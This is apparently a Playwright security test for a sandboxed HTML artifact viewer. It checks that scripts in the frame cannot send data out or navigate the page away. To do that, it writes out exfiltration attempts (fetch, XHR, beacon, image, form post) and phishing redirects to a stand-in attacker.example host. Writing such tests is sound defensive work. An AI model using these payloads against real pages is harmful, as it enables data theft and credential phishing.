/** Bounded browser proof for the phone artifact's native data: document.
 * Run through scripts/validation-admission.ts on an authorized test VM.
 * All network is intercepted; no Podium instance or account is involved. */
import assert from 'node:assert/strict'
import { chromium, webkit } from 'playwright'
import { htmlDataUri, sandboxedArtifactHtml } from '../src/lib/issue-artifacts'

const engine = process.argv.includes('--webkit') ? webkit : chromium
const browser = await engine.launch({
  headless: true,
  ...(engine === chromium ? { args: ['--no-sandbox'] } : {}),
})
try {
  const context = await browser.newContext({ viewport: { width: 390, height: 844 } })
  const requests: string[] = []
  const origin = 'https://podium.example'
  const url = `${origin}/files/artifact/issue/art/index.html`
  await context.route('**/*', (route) => {
    requests.push(route.request().url())
    return route.fulfill({ contentType: 'text/html', body: '<h1>External page</h1>' })
  })
  const page = await context.newPage()
  let popups = 0
  context.on('page', () => popups++)
  const sample = `<!doctype html><html><head><title>Artifact preview</title>
    <style>body{margin:0;padding:24px;font:18px system-ui;background:#f8fafc;color:#172033}
    button{padding:14px 20px;font:inherit;border:0;border-radius:12px;background:#3158c7;color:white}
    input{padding:12px;font:inherit;width:85%;margin:12px 0}</style></head><body>
    <h1>Interactive concept</h1><p>Scripts work inside the artifact sandbox.</p>
    <button id="counter" onclick="this.textContent='Clicked'">Try interaction</button>
    <form action="https://attacker.example/collect" method="post"><input name="secret" value="synthetic"><button id="submit">Submit</button></form>
    <a id="top" target="_top" href="https://attacker.example/sign-in">Top navigation</a>
    <a id="blank" target="_blank" href="https://attacker.example/sign-in">Popup navigation</a>
    </body></html>`
  const open = async (html = sample) => {
    requests.length = 0
    await page.goto(htmlDataUri(sandboxedArtifactHtml(html, url)))
    const frame = page.frames().find((candidate) => candidate.parentFrame() === page.mainFrame())
    assert(frame, 'sandboxed srcdoc frame mounted')
    await frame.locator('#counter').waitFor()
    return frame
  }
  let frame = await open()
  await frame.locator('#counter').click()
  assert.equal(await frame.locator('#counter').textContent(), 'Clicked')
  assert.equal(await frame.evaluate(() => window.origin), 'null', 'opaque child origin')
  await frame.evaluate(() => {
    try {
      parent.document.body.textContent = 'escaped'
    } catch {}
    try {
      localStorage.setItem('secret', 'value')
    } catch {}
    void fetch('https://attacker.example/fetch').catch(() => {})
    const xhr = new XMLHttpRequest()
    xhr.open('POST', 'https://attacker.example/xhr')
    xhr.send('synthetic')
    navigator.sendBeacon('https://attacker.example/beacon', 'synthetic')
    new Image().src = 'https://attacker.example/image?secret=synthetic'
    const script = document.createElement('script')
    script.src = 'https://attacker.example/script.js'
    document.body.append(script)
    const nested = document.createElement('iframe')
    nested.src = 'https://attacker.example/frame'
    document.body.append(nested)
    document.querySelector('form')?.requestSubmit()
  })
  // CSP dispatches blocked resource/navigation errors asynchronously.
  await page.waitForTimeout(200)
  assert.deepEqual(requests, [], 'no fetch, XHR, beacon, image, script, frame or form egress')
  assert.equal(await page.locator('#podium-artifact-frame').count(), 1, 'parent DOM intact')

  for (const attack of ['location', 'replace', 'top', 'parent', 'meta', 'link', 'popup', 'form']) {
    frame = await open()
    const initialUrl = page.url()
    if (attack === 'link') await frame.locator('#top').click()
    else if (attack === 'popup') await frame.locator('#blank').click()
    else if (attack === 'form') await frame.locator('#submit').click()
    else {
      await frame.evaluate((kind) => {
        const destination = 'https://attacker.example/podium-sign-in'
        try {
          if (kind === 'location') location.href = destination
          if (kind === 'replace') location.replace(destination)
          if (kind === 'top' && top) top.location.href = destination
          if (kind === 'parent') parent.location.href = destination
          if (kind === 'meta') {
            const meta = document.createElement('meta')
            meta.httpEquiv = 'refresh'
            meta.content = `0;url=${destination}`
            document.head.append(meta)
          }
        } catch {}
      }, attack)
    }
    await page.waitForTimeout(200)
    assert.deepEqual(requests, [], `${attack}: navigation never reaches the network`)
    assert.equal(page.url(), initialUrl, `${attack}: viewer wrapper stays put`)
    assert.equal(popups, 0, `${attack}: no popup opens`)
  }

  frame = await open(`<!-- <head>decoy</head> -->${sample}`)
  await frame.evaluate(() => {
    document
      .querySelectorAll('meta[http-equiv="Content-Security-Policy"]')
      .forEach((meta) => {
        meta.remove()
      })
    void fetch('https://attacker.example/removed-meta').catch(() => {})
    location.href = 'https://attacker.example/removed-meta'
  })
  await page.waitForTimeout(200)
  assert.deepEqual(
    requests,
    [],
    'parent CSP persists when child markup or scripts hide/remove its meta',
  )

  frame = await open()
  await frame.locator('#counter').click()
  const screenshot = `/tmp/pod-8719-artifact-${engine.name()}.png`
  await page.screenshot({ path: screenshot })
  console.log(
    JSON.stringify({
      result: 'artifact security proof passed',
      engine: engine.name(),
      version: browser.version(),
      navigationAttacks: 8,
      unexpectedRequests: requests.length,
      screenshot,
    }),
  )
} finally {
  await browser.close()
}
